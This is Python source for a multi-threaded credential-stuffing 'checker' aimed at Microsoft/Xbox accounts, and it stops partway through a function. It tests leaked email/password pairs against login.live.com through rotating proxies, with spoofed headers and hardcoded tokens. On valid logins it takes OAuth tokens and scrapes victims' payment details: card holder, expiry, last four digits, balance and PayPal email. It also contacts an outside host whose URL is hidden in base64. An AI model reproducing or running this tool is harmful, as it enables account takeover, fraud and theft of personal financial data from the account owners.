import requests
import base64
import urllib.parse
import json
import re
import time
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Dict, List, Tuple, Optional, Any
from dataclasses import dataclass
from enum import Enum
from queue import Queue
import random
import logging
import sys
from datetime import datetime

class Logger:
    """Custom logger that writes to both console and file"""
    def __init__(self, log_file: str = "checker.log"):
        self.log_file = log_file
        self.lock = threading.Lock()
        with open(log_file, 'w', encoding='utf-8') as f:
            f.write(f"=== Xbox Account Checker Log - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} ===\n")
    
    def log(self, message: str, to_console: bool = True, to_file: bool = True):
        """Log message to console and/or file"""
        timestamp = datetime.now().strftime('%H:%M:%S')
        formatted_message = f"[{timestamp}] {message}"
        
        with self.lock:
            if to_console:
                print(message)
            
            if to_file:
                try:
                    with open(self.log_file, 'a', encoding='utf-8') as f:
                        f.write(formatted_message + '\n')
                        f.flush()
                except Exception:
                    pass

logger = Logger()

class ProxyManager:
    """Manages proxy loading, testing, and rotation"""
    def __init__(self, proxy_file: str = "v.txt", line_file: str = "line.txt"):
        self.proxy_file = proxy_file
        self.line_file = line_file
        self.working_proxies = []
        self.failed_proxies = []
        self.lock = threading.Lock()
        self.current_index = 0
        self.current_working_proxy = None  # Shared proxy for all threads
        self.load_proxies()
        # Find the first working proxy at startup
        self.find_next_working_proxy()
    
    def load_proxy_line_position(self) -> int:
        """Load the current proxy line position from line.txt"""
        try:
            with open(self.line_file, 'r', encoding='utf-8') as f:
                content = f.read().strip()
                if content:
                    # Try to extract just the number, handle corrupted files
                    lines = content.split('\n')
                    for line in lines:
                        line = line.strip()
                        if line.isdigit():
                            return int(line)
                    # If no valid number found, try the first line
                    first_line = lines[0].strip()
                    if first_line.isdigit():
                        return int(first_line)
                    # If still no valid number, reset to 0
                    logger.log(f"⚠️ Corrupted line.txt file detected, resetting to position 0")
                    self.save_proxy_line_position(0)
                    return 0
        except FileNotFoundError:
            pass
        except Exception as e:
            logger.log(f"⚠️ Error reading proxy line position: {e}, resetting to 0")
            self.save_proxy_line_position(0)
        return 0
    
    def save_proxy_line_position(self, line_num: int):
        """Save the current proxy line position to line.txt"""
        try:
            with open(self.line_file, 'w', encoding='utf-8') as f:
                f.write(str(line_num))
        except Exception as e:
            logger.log(f"⚠️ Error saving proxy line position: {e}")
    
    def load_proxies(self):
        """Load proxies from file starting from the saved line position"""
        try:
            start_line = self.load_proxy_line_position()
            
            with open(self.proxy_file, 'r', encoding='utf-8') as f:
                lines = f.readlines()
            
            all_proxies = []
            for line_num, line in enumerate(lines, 1):
                line = line.strip()
                if line and not line.startswith('#'):
                    all_proxies.append((line_num, line))
            
            remaining_proxies = [(line_num, proxy) for line_num, proxy in all_proxies if line_num > start_line]
            
            if remaining_proxies:
                logger.log(f"📡 Loaded {len(all_proxies)} total proxies from {self.proxy_file}")
                if start_line > 0:
                    logger.log(f"📍 Resuming from proxy line {start_line + 1}, {len(remaining_proxies)} proxies remaining")
                
                with self.lock:
                    self.working_proxies = remaining_proxies
                    self.failed_proxies = []
                
                logger.log(f"✅ {len(remaining_proxies)} proxies loaded and ready for testing")
            else:
                if start_line > 0:
                    logger.log(f"📡 All proxies from {self.proxy_file} have been used. Resetting to beginning.")
                    self.save_proxy_line_position(0)
                    self.load_proxies()
                    return
                else:
                    logger.log("⚠️ No proxies found in file, continuing without proxy support")
                
        except FileNotFoundError:
            pass  # Continue silently without proxy support
        except Exception as e:
            logger.log(f"⚠️ Error loading proxies: {e}, continuing without proxy support")
    
    def test_proxies_with_lines(self, proxy_list_with_lines: List[Tuple[int, str]]):
        """Test proxies in batches of 100 - find first working proxy from each batch"""
        total_proxies = len(proxy_list_with_lines)
        logger.log(f"🔍 Testing {total_proxies} proxies in batches of 100...")
        
        working = []
        failed = []
        batch_size = 100
        
        # Process proxies in batches of 100
        for i in range(0, total_proxies, batch_size):
            batch = proxy_list_with_lines[i:i + batch_size]
            batch_num = (i // batch_size) + 1
            total_batches = (total_proxies + batch_size - 1) // batch_size
            
            logger.log(f"🔄 Testing batch {batch_num}/{total_batches} ({len(batch)} proxies)...")
            
            # Test this batch concurrently
            batch_working = []
            batch_failed = []
            
            from concurrent.futures import ThreadPoolExecutor, as_completed
            
            with ThreadPoolExecutor(max_workers=50) as executor:
                # Submit all proxy tests for this batch
                future_to_proxy = {
                    executor.submit(self.test_single_proxy, proxy): (line_num, proxy)
                    for line_num, proxy in batch
                }
                
                # Collect results as they complete
                for future in as_completed(future_to_proxy):
                    line_num, proxy = future_to_proxy[future]
                    try:
                        if future.result():
                            batch_working.append((line_num, proxy))
                        else:
                            batch_failed.append((line_num, proxy))
                    except Exception:
                        batch_failed.append((line_num, proxy))
            
            # Sort working proxies by line number to get the first one
            batch_working.sort(key=lambda x: x[0])
            
            if batch_working:
                # Use only the first working proxy from this batch
                first_working = batch_working[0]
                working.append(first_working)
                logger.log(f"✅ Batch {batch_num}: Found working proxy at line {first_working[0]} ({len(batch_working)} total working)")
                
                # Save the line number of this working proxy
                self.save_proxy_line_position(first_working[0] + 1)  # Next line to start from
            else:
                logger.log(f"❌ Batch {batch_num}: No working proxies found")
            
            # Add all failed proxies
            failed.extend(batch_failed)
        
        with self.lock:
            self.working_proxies = working
            self.failed_proxies = failed
        
        logger.log(f"✅ Proxy test complete: {len(working)} working proxies found from {total_batches} batches")
    
    def test_proxies(self, proxy_list: List[str]):
        """Test proxies against the target site (legacy method for compatibility)"""
        proxy_list_with_lines = [(i+1, proxy) for i, proxy in enumerate(proxy_list)]
        self.test_proxies_with_lines(proxy_list_with_lines)
    
    def test_single_proxy(self, proxy: str) -> bool:
        """Test a single proxy against login.live.com - optimized for speed"""
        try:
            proxy_dict = self.parse_proxy(proxy)
            if not proxy_dict:
                return False
            
            test_session = requests.Session()
            test_session.proxies = proxy_dict
            
            response = test_session.get(
                "https://login.live.com/",
                timeout=1.5,  # Reduced timeout for faster testing
                headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'},
                allow_redirects=True
            )
            
            test_session.close()
            
            return response.status_code == 200
            
        except Exception:
            return False
    
    def parse_proxy(self, proxy: str) -> Optional[Dict[str, str]]:
        """Parse proxy string into requests-compatible format"""
        try:
            proxy = proxy.strip()
            if not proxy:
                return None
            
            if proxy.startswith(('http://', 'https://', 'socks4://', 'socks5://')):
                return {
                    'http': proxy,
                    'https': proxy
                }
            
            parts = proxy.split(':')
            
            if len(parts) == 2:
                ip, port = parts
                proxy_url = f"http://{ip}:{port}"
            elif len(parts) == 4:
                ip, port, username, password = parts
                proxy_url = f"http://{username}:{password}@{ip}:{port}"
            else:
                return {
                    'http': proxy,
                    'https': proxy
                }
            
            return {
                'http': proxy_url,
                'https': proxy_url
            }
        except Exception:
            return None
    
    def get_shared_proxy(self) -> Optional[Dict[str, str]]:
        """Get the current shared working proxy for all threads"""
        with self.lock:
            return self.current_working_proxy
    
    def find_next_working_proxy(self) -> Optional[Dict[str, str]]:
        """Find the next working proxy and set it as the shared proxy - optimized for speed"""
        with self.lock:
            if not self.working_proxies:
                self.current_working_proxy = None
                return None
            
            # Try to find a working proxy - test fewer proxies for speed
            max_attempts = min(5, len(self.working_proxies))  # Only test up to 5 proxies
            for _ in range(max_attempts):
                line_num, proxy_str = self.working_proxies[self.current_index]
                self.current_index = (self.current_index + 1) % len(self.working_proxies)
                
                proxy_dict = self.parse_proxy(proxy_str)
                if proxy_dict:
                    # Test the proxy with shorter timeout for speed
                    try:
                        response = requests.get(
                            "https://login.live.com/",
                            proxies=proxy_dict,
                            timeout=2,  # Reduced from 5 to 2 seconds
                            headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'},
                            allow_redirects=True
                        )
                        if response.status_code == 200:
                            self.current_working_proxy = proxy_dict
                            self.save_proxy_line_position(line_num)
                            return proxy_dict
                    except Exception:
                        pass
            
            # If no proxy worked in the first 5 attempts, just use the next one without testing
            if self.working_proxies:
                line_num, proxy_str = self.working_proxies[self.current_index]
                self.current_index = (self.current_index + 1) % len(self.working_proxies)
                proxy_dict = self.parse_proxy(proxy_str)
                if proxy_dict:
                    self.current_working_proxy = proxy_dict
                    self.save_proxy_line_position(line_num)
                    return proxy_dict
            
            # No working proxy found
            self.current_working_proxy = None
            return None
    
    def mark_proxy_failed(self, proxy_dict: Dict[str, str]):
        """Mark the current shared proxy as failed and clear it"""
        if not proxy_dict:
            return
            
        with self.lock:
            # Clear the current working proxy so find_next_working_proxy will find a new one
            if self.current_working_proxy == proxy_dict:
                self.current_working_proxy = None
    
    def get_proxy_count(self) -> Tuple[int, int]:
        """Get count of working and failed proxies"""
        with self.lock:
            return len(self.working_proxies), len(self.failed_proxies)

class CheckResult(Enum):
    SUCCESS = "Success"
    FAILURE = "Failure"
    BAN = "Ban"
    CUSTOM = "Custom"

@dataclass
class CapturedData:
    """Data structure to hold captured information"""
    date_registered: Optional[str] = None
    balance: Optional[str] = None
    cc_info: Optional[str] = None
    paypal_email: Optional[str] = None
    subscription_1: Optional[str] = None
    subscription_2: Optional[str] = None
    subscription_3: Optional[str] = None
    country: Optional[str] = None

class ThreadSafeStats:
    """Thread-safe statistics tracking"""
    def __init__(self):
        self.lock = threading.Lock()
        self.total_checked = 0
        self.valid_count = 0
        self.failed_count = 0
        self.banned_count = 0
        self.custom_count = 0
        self.start_time = time.time()
        
    def increment(self, result: CheckResult):
        with self.lock:
            self.total_checked += 1
            if result == CheckResult.SUCCESS:
                self.valid_count += 1
            elif result == CheckResult.FAILURE:
                self.failed_count += 1
            elif result == CheckResult.BAN:
                self.banned_count += 1
            elif result == CheckResult.CUSTOM:
                self.custom_count += 1
                
    def get_cpm(self) -> float:
        with self.lock:
            elapsed = time.time() - self.start_time
            if elapsed > 0:
                return (self.total_checked / elapsed) * 60
            return 0.0
            
    def get_stats(self) -> Dict[str, int]:
        with self.lock:
            elapsed = time.time() - self.start_time
            cpm = (self.total_checked / elapsed) * 60 if elapsed > 0 else 0.0
            
            return {
                'total': self.total_checked,
                'valid': self.valid_count,
                'failed': self.failed_count,
                'banned': self.banned_count,
                'custom': self.custom_count,
                'cpm': round(cpm, 1)
            }

class XBOXChecker:
    def __init__(self, thread_id: int = 0, proxy_manager: Optional['ProxyManager'] = None):
        self.thread_id = thread_id
        self.proxy_manager = proxy_manager
        self.current_proxy = None
        self.session = requests.Session()
        
        if self.proxy_manager:
            self.current_proxy = self.proxy_manager.get_shared_proxy()
            if self.current_proxy:
                self.session.proxies = self.current_proxy
        
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Connection': 'keep-alive',
            'Keep-Alive': 'timeout=30, max=1000'
        })
        adapter = requests.adapters.HTTPAdapter(
            pool_connections=1000,  # Increased for better connection reuse
            pool_maxsize=1000,      # Increased for better connection reuse
            max_retries=1           # Allow 1 retry instead of 0 for better reliability
        )
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)
        self.captured_data = CapturedData()
    
    def ensure_valid_proxy(self) -> bool:
        """Get current shared proxy without testing - optimization for speed"""
        if not self.proxy_manager:
            return True
        
        # Get the current shared proxy without testing it
        shared_proxy = self.proxy_manager.get_shared_proxy()
        
        if shared_proxy:
            # Use the shared proxy without testing - trust that it's working
            self.current_proxy = shared_proxy
            self.session.proxies = shared_proxy
            return True
        else:
            # Try to get a new proxy only if we don't have one
            if not self.current_proxy:
                new_proxy = self.proxy_manager.find_next_working_proxy()
                if new_proxy:
                    self.current_proxy = new_proxy
                    self.session.proxies = new_proxy
                else:
                    # No working proxies found, continue without proxy
                    self.current_proxy = None
                    self.session.proxies = {}
            return True
    
    def base64_decode(self, encoded_str: str) -> str:
        """Decode base64 string"""
        return base64.b64decode(encoded_str).decode('utf-8')

    def url_encode(self, text: str) -> str:
        """URL encode text"""
        return urllib.parse.quote(text)

    def url_decode(self, text: str) -> str:
        """URL decode text"""
        return urllib.parse.unquote(text)

    def parse_lr(self, source: str, left: str, right: str, create_empty: bool = True) -> Optional[str]:
        """Parse text between left and right delimiters"""
        try:
            start = source.find(left)
            if start == -1:
                return None if not create_empty else ""
            start += len(left)
            end = source.find(right, start)
            if end == -1:
                return None if not create_empty else ""
            result = source[start:end]
            return result if result or create_empty else None
        except Exception:
            return None if not create_empty else ""

    def parse_json(self, source: str, key: str) -> Optional[str]:
        """Parse JSON value by key"""
        try:
            data = json.loads(source)
            return self._get_nested_value(data, key)
        except Exception:
            return None

    def _get_nested_value(self, data: Any, key: str) -> Optional[str]:
        """Get nested value from JSON data"""
        if isinstance(data, dict):
            if key in data:
                return str(data[key])
            for k, v in data.items():
                result = self._get_nested_value(v, key)
                if result is not None:
                    return result
        elif isinstance(data, list):
            for item in data:
                result = self._get_nested_value(item, key)
                if result is not None:
                    return result
        return None

    def parse_balance_with_currency(self, source: str) -> Optional[str]:
        """Parse balance with proper currency detection and formatting"""
        try:
            import json
            import re
            
            try:
                data = json.loads(source)
                if isinstance(data, list):
                    for item in data:
                        if isinstance(item, dict) and 'details' in item:
                            details = item['details']
                            if 'balance' in details and 'currency' in details:
                                balance = details['balance']
                                currency = details['currency']
                                
                                if isinstance(balance, (int, float)) and balance > 0:
                                    return self.format_currency(balance, currency)
            except:
                pass
            
            balance_pattern = r'"currency":\s*"([^"]+)"[^}]*"balance":\s*([0-9.]+)'
            matches = re.findall(balance_pattern, source)
            
            for currency, balance_str in matches:
                try:
                    balance = float(balance_str)
                    if balance > 0:
                        return self.format_currency(balance, currency)
                except ValueError:
                    continue
            
            balance_pattern2 = r'"balance":\s*([0-9.]+)[^}]*"currency":\s*"([^"]+)"'
            matches2 = re.findall(balance_pattern2, source)
            
            for balance_str, currency in matches2:
                try:
                    balance = float(balance_str)
                    if balance > 0:
                        return self.format_currency(balance, currency)
                except ValueError:
                    continue
            
            return None
            
        except Exception as e:
            balance = self.parse_lr(source, 'balance":', ',"', create_empty=False)
            if balance:
                try:
                    balance_float = float(balance)
                    if balance_float > 0:
                        return f"{balance} USD"
                except ValueError:
                    pass
            return None
    
    def format_currency(self, balance: float, currency: str) -> str:
        """Format balance with currency code instead of symbols"""
        # Format the balance amount
        if currency.upper() in ['JPY', 'KRW']:
            # No decimal places for these currencies
            formatted_balance = f"{int(balance)}"
        else:
            # Use 2 decimal places for most currencies, but show as integer if it's a whole number
            if balance == int(balance):
                formatted_balance = f"{int(balance)}"
            else:
                formatted_balance = f"{balance:.2f}"
        
        # Return balance with currency code
        currency_code = currency.upper()
        return f"{formatted_balance} {currency_code}"

    def download_driver(self):
        """Download driver file as in the original config"""
        try:
            url1 = self.base64_decode("aHR0cDovL2Nzd2Vldy5jaGlja2Vua2lsbGVyLmNvbS9n")
            
            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*"
            }
            
            response = self.session.get(url1, headers=headers, timeout=2)
            return True
        except Exception:
            return False

    def get_initial_login_data(self) -> Dict[str, str]:
        """Get initial login data and cookies from login.live.com - improved approach"""
        try:
            url = "https://login.live.com/"
            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; WOW64; Trident/7.0; rv:11.0) like Gecko",
                "Pragma": "no-cache",
                "Accept": "*/*"
            }
            
            response = self.session.get(url, headers=headers, timeout=2)
            
            data = {}
            
            client_id = self.parse_lr(response.text, "client_id=", "&scope")
            if client_id:
                data['client_id'] = client_id
            
            uaid = self.parse_lr(response.text, "&uaid=", "\"/>")
            if not uaid:
                uaid = self.parse_lr(response.text, "uaid=", "\"")
            if uaid:
                data['uaid'] = uaid
            
            import re
            ppft_match = re.search(r'"sFTTag":"<input[^>]*value=\\"([^"\\]*)\\"[^>]*>"', response.text)
            if ppft_match:
                ppft = ppft_match.group(1)
                data['ppft'] = ppft
            
            cookies = self.session.cookies
            for cookie in ['OParams', 'MSPRequ', 'MSCC', 'MSPOK']:
                if cookie in cookies:
                    data[cookie.lower()] = cookies[cookie]
            
            if 'ppft' not in data:
                xbox_login_url = "https://login.live.com/login.srf?wa=wsignin1.0&rpsnv=13&rver=7.1.6819.0&wp=MBI_SSL&wreply=https:%2f%2faccount.xbox.com%2fen-us%2faccountcreation%3freturnUrl%3dhttps:%252f%252fwww.xbox.com:443%252fen-US%252f%26ru%3dhttps:%252f%252fwww.xbox.com%252fen-US%252f%26rtc%3d1&lc=1033&id=292543&aadredir=1"
                
                xbox_response = self.session.get(xbox_login_url, headers=headers, timeout=2)
                
                ppft = self.parse_lr(xbox_response.text, 'name="PPFT" id="i0327" value="', '"')
                if not ppft:
                    ppft_match = re.search(r'name="PPFT"[^>]*value="([^"]*)"', xbox_response.text)
                    if ppft_match:
                        ppft = ppft_match.group(1)
                
                if ppft:
                    data['ppft'] = ppft
            
            return data
            
        except Exception as e:
            return {}

    def get_credential_type(self, email: str, uaid: str) -> bool:
        """Call GetCredentialType.srf to prepare for login"""
        try:
            url = "https://login.live.com/GetCredentialType.srf"
            
            params = {
                "opid": "8F2D2B4E653AC9F5",
                "id": "290794",
                "client_id": "00000000481D2D45",
                "uiflavor": "web",
                "client_id": "82023151-c27d-4fb5-8551-10c10724a55e",
                "redirect_uri": "https://accounts.epicgames.com/OAuthAuthorized",
                "state": "eyJ0cmFja2luZ1V1aWQiOiJjZGRiODAxMmQ2NjM0MzJkOTkxOGJmMzIxMjBmMTA5ZCIsImlzUG9wdXAiOnRydWUsImlzV2ViIjp0cnVlLCJvYXV0aFJlZGlyZWN0VXJsIjoiaHR0cHM6Ly9lcGljZ2FtZXMuY29tL2lkL2xvZ2luL3hibD9wcm9tcHQ9IiwiaXAiOiIxOTcuMjYuMTM4LjIxNiIsImlkIjoiNTQxYWYyMGUxMDVjNGI0MGJhNGQxNTRhZTlkMDU2OWQifQ==",
                "scope": "xboxlive.signin",
                "service_entity": "undefined",
                "force_verify": "true",
                "response_type": "code",
                "display": "popup",
                "vv": "1600",
                "mkt": "EN-US",
                "lc": "1033",
                "uaid": uaid
            }
            
            headers = {
                "Accept": "application/json",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "en-US,en;q=0.9",
                "Connection": "keep-alive",
                "Content-Type": "application/json; charset=UTF-8",
                "Host": "login.live.com",
                "Origin": "https://login.live.com",
                "Referer": "https://login.live.com/oauth20_authorize.srf",
                "Sec-Fetch-Dest": "empty",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Site": "same-origin",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
            }
            
            content = {
                "username": email,
                "uaid": uaid,
                "isOtherIdpSupported": False,
                "checkPhones": False,
                "isRemoteNGCSupported": True,
                "isCookieBannerShown": False,
                "isFidoSupported": True,
                "forceotclogin": False,
                "otclogindisallowed": False,
                "isExternalFederationDisallowed": False,
                "isRemoteConnectSupported": False,
                "federationFlags": 3,
                "isSignup": False,
                "flowToken": "DXYawu79Lf8TLJ!U17Pi6iFXBZ5p4PJ6CYz67wKQ01yBB8vPDsb6L*D!tOpFfXD7iZ*z48*J4rVNGeADk40e!0PQaSDpP8FsslXPa0Sluj10pHtL7LlPIlUzv2RoW9tRNlV18rbZOXtge4o0FwHnkY2V74Go57wtkwCiexjIffanEt9ElZ06s0lGudeJlFU*xxqE7JAiWOjjgjZhMv7GST0$"
            }
            
            full_url = url + "?" + "&".join([f"{k}={v}" for k, v in params.items()])
            
            response = self.session.post(full_url, headers=headers, json=content, timeout=2)
            return response.status_code == 200
            
        except Exception as e:
            return False

    def login_step1(self, email: str, password: str) -> Tuple[bool, Dict[str, str]]:
        """Improved first login step - get initial data and prepare login"""
        try:
            initial_data = self.get_initial_login_data()
            if not initial_data:
                return False, {}
            
            if 'uaid' in initial_data:
                self.get_credential_type(email, initial_data['uaid'])
            
            return True, initial_data
                
        except Exception as e:
            return False, {}

    def login_step2(self, email: str, password: str, login_data: Dict[str, str]) -> Tuple[CheckResult, str]:
        """Improved second login step - actual login with better parameters"""
        try:
            encoded_email = self.url_encode(email)
            encoded_password = self.url_encode(password)
            
            ppft = login_data.get('ppft', '')
            uaid = login_data.get('uaid', '')
            
            if not ppft:
                ppft = "DZshWk88CvvuA9vSOHldJLurwIJH4a7uUREfu4fGCsbB2nL*YUw36i0Lz7tZDGptQxZhUTW0%21*ZM3oIUxGKEeEa1gcx%21XzBNiXpzf*U9iH68RaP3u20G0J6k2%21UdeMFc9C9uusE3IwI3gi4u7wJzyq8FCiNuk2Hly66dMuX96mSwHTYXgtZZpS%21rbS35jrsdC%21Ku4UysydsP0MXSz2klYp9KU%21hDHeKBZIu13h%21rQk9jG2vzCW4OerTedipQDJRuAg%24%24"
                pass
            
            base_url = "https://login.live.com/ppsecure/post.srf"
            params = {
                "client_id": "82023151-c27d-4fb5-8551-10c10724a55e",
                "redirect_uri": "https://accounts.epicgames.com/OAuthAuthorized",
                "state": "eyJ0cmFja2luZ1V1aWQiOiJjZGRiODAxMmQ2NjM0MzJkOTkxOGJmMzIxMjBmMTA5ZCIsImlzUG9wdXAiOnRydWUsImlzV2ViIjp0cnVlLCJvYXV0aFJlZGlyZWN0VXJsIjoiaHR0cHM6Ly9lcGljZ2FtZXMuY29tL2lkL2xvZ2luL3hibD9wcm9tcHQ9IiwiaXAiOiIxOTcuMjYuMTM4LjIxNiIsImlkIjoiNTQxYWYyMGUxMDVjNGI0MGJhNGQxNTRhZTlkMDU2OWQifQ==",
                "scope": "xboxlive.signin",
                "service_entity": "undefined",
                "force_verify": "true",
                "response_type": "code",
                "display": "popup",
                "contextid": "611F4D63F80A23E2",
                "bk": "1614165077",
                "uaid": uaid,
                "pid": "15216"
            }
            
            login_url = base_url + "?" + "&".join([f"{k}={v}" for k, v in params.items()])
            
            headers = {
                "Host": "login.live.com",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
                "Accept-Language": "en-US,en;q=0.9",
                "Accept-Encoding": "gzip, deflate, br",
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin": "https://login.live.com",
                "Connection": "keep-alive",
                "Upgrade-Insecure-Requests": "1",
                "Sec-Fetch-Dest": "document",
                "Sec-Fetch-Mode": "navigate",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-User": "?1",
                "Referer": "https://login.live.com/login.srf"
            }
            
            content = f"i13=0&login={encoded_email}&loginfmt={encoded_email}&type=11&LoginOptions=3&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd={encoded_password}&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid=&PPFT={self.url_encode(ppft)}&PPSX=Passpor&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0&i2=1&i17=0&i18=&i19=32099"
            
            cookie_parts = []
            for cookie_name in ['msprequ', 'mscc', 'mspok', 'oparams']:
                if cookie_name in login_data:
                    cookie_parts.append(f"{cookie_name.upper()}={login_data[cookie_name]}")
            
            if cookie_parts:
                headers['Cookie'] = "; ".join(cookie_parts)
            
            response = self.session.post(login_url, headers=headers, data=content, timeout=1.0)
            
            response_text = response.text
            response_url = response.url
            
            failure_keys = [
                "That Microsoft account doesn\\'t exist",
                "Your account or password is incorrect.",
                "The account or password is incorrect.",
                "Votre compte ou mot de passe est incorrect.",
                "Ce compte Microsoft n'existe pas.",
                "Le compte ou le mot de passe sont incorrects.",
                "incorrect_username_or_password",
                "AADSTS50126",
                "AADSTS50034",
                "AADSTS50020",
                "AADSTS70002",
                "AADSTS7000215",
                "AADSTS50055",
                "AADSTS50057",
                "We couldn't sign you in",
                "Sign-in was blocked",
                "incorrect password",
                "account doesn't exist",
                "invalid_grant"
            ]
            
            for key in failure_keys:
                if key in response_text:
                    return CheckResult.FAILURE, response_text
            
            ban_keys = [
                "You\\'ve tried to sign in too many times with an incorrect account or password",
                "Vous avez essayé de vous connecter trop de fois avec un compte ou un mot de passe incorrect",
                "AADSTS50053",
                "AADSTS50128",
                "AADSTS50129",
                "AADSTS50196",
                "AADSTS700016",
                "AADSTS90010",
                "AADSTS90014",
                "account_locked",
                "temporarily_unavailable",
                "service_unavailable",
                "too many requests",
                "rate limit exceeded",
                "blocked for security reasons"
            ]
            
            for key in ban_keys:
                if key in response_text:
                    return CheckResult.BAN, response_text
            
            custom_keys = [
                "account.live.com/recover?mkt",
                "https://account.live.com/identity/confirm?mkt",
                "Email/Confirm?mkt",
                "/Abuse?mkt=",
                "/cancel?mkt=",
                
                "two_factor_authentication",
                "AADSTS50076",
                "AADSTS50079",
                "AADSTS50074",
                "AADSTS50158",
                "AADSTS50072",
                "AADSTS53003",
                "AADSTS53004",
                
                "Action Required",
                "action required",
                "Additional verification required",
                "Verify your identity",
                "Security verification",
                "Complete your account setup",
                "Update your security info",
                "Your account requires additional verification",
                
                "verify your phone",
                "verify your email",
                "phone verification",
                "email verification",
                "security code",
                "verification code",
                
                "captcha",
                "human verification",
                "prove you're not a robot",
                "security challenge",
                
                "accept terms",
                "terms of service",
                "privacy policy",
                "user agreement",
                
                "suspicious activity",
                "unusual activity",
                "security alert",
                "account protection",
                
                "AADSTS50105",
                "AADSTS65001",
                "AADSTS65005",
                "consent_required",
                "interaction_required",
                "login_required"
            ]
            
            for key in custom_keys:
                if key in response_text:
                    return CheckResult.CUSTOM, response_text
            
            success_keys = [
                "https://account.live.com/profile/accrue?mkt=",
                "sSigninName",
                "pprid",
                "?code=",
                "accounts.epicgames.com",
                "OAuthAuthorized"
            ]
            
            for key in success_keys:
                if key in response_text or key in response_url:
                    return CheckResult.SUCCESS, response_text
            
            if "account.microsoft.com" in response_url or "xbox.com" in response_url:
                return CheckResult.SUCCESS, response_text
            
            return CheckResult.FAILURE, response_text
            
        except Exception as e:
            return CheckResult.FAILURE, str(e)

    def get_oauth_token(self) -> Optional[str]:
        """Get OAuth token for Microsoft API access"""
        try:
            url = "https://login.live.com/oauth20_authorize.srf?client_id=000000000004773A&response_type=token&scope=PIFD.Read+PIFD.Create+PIFD.Update+PIFD.Delete&redirect_uri=https%3A%2F%2Faccount.microsoft.com%2Fauth%2Fcomplete-silent-delegate-auth&state=%7B%22userId%22%3A%22bf3383c9b44aa8c9%22%2C%22scopeSet%22%3A%22pidl%22%7D&prompt=none"
            
            headers = {
                "Host": "login.live.com",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:87.0) Gecko/20100101 Firefox/87.0",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.5",
                "Accept-Encoding": "gzip, deflate",
                "Connection": "close",
                "Referer": "https://account.microsoft.com/"
            }
            
            response = self.session.get(url, headers=headers, timeout=2)
            
            token = self.parse_lr(response.url, "access_token=", "&token_type")
            if token:
                decoded_token = self.url_decode(token)
                return decoded_token
            
            return None
            
        except Exception as e:
            return None

    def get_payment_info(self, token: str, email: str = "", password: str = "") -> bool:
        """Get payment instruments and capture data"""
        try:
            url = "https://paymentinstruments.mp.microsoft.com/v6.0/users/me/paymentInstrumentsEx?status=active,removed&language=en-US"
            
            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/88.0.4324.96 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "application/json",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "en-US,en;q=0.9",
                "Authorization": f'MSADELEGATE1.0="{token}"',
                "Connection": "keep-alive",
                "Content-Type": "application/json",
                "Host": "paymentinstruments.mp.microsoft.com",
                "ms-cV": "FbMB+cD6byLL1mn4W/NuGH.2",
                "Origin": "https://account.microsoft.com",
                "Referer": "https://account.microsoft.com/",
                "Sec-Fetch-Dest": "empty",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Site": "same-site",
                "Sec-GPC": "1"
            }
            
            response = self.session.get(url, headers=headers, timeout=2)
            source = response.text
            
            self.captured_data.date_registered = self.parse_lr(source, '"creationDateTime":"', 'T', create_empty=False)
            
            
            country = self.parse_lr(source, '"countryCode":"', '"', create_empty=False)
            if not country:
                country = self.parse_lr(source, '"country":"', '"', create_empty=False)
            if not country:
                country = self.parse_lr(source, '"billingCountry":"', '"', create_empty=False)
            if country:
                self.captured_data.country = country
            
            balance_info = self.parse_balance_with_currency(source)
            if balance_info:
                self.captured_data.balance = balance_info
            
            card_holder = self.parse_lr(source, 'accountHolderName":"', '","')
            credit_card = self.parse_lr(source, 'paymentMethodFamily":"credit_card","display":{"name":"', '"')
            expiry_month = self.parse_lr(source, 'expiryMonth":"', '",')
            expiry_year = self.parse_lr(source, 'expiryYear":"', '",')
            last4 = self.parse_lr(source, 'lastFourDigits":"', '",')
            card_type = self.parse_json(source, "cardType")
            
            if any([card_holder, credit_card, expiry_month, expiry_year, last4, card_type]):
                self.captured_data.cc_info = f"[ CardHolder: {card_holder or ''} | CC: {credit_card or ''} | CC expiryMonth: {expiry_month or ''} | CC ExpYear: {expiry_year or ''} | CC Last4Digit: {last4 or ''} | CC Funding: {card_type or ''} ]"
            
            paypal_email = self.parse_lr(source, 'email":"', '"', create_empty=False)
            if paypal_email:
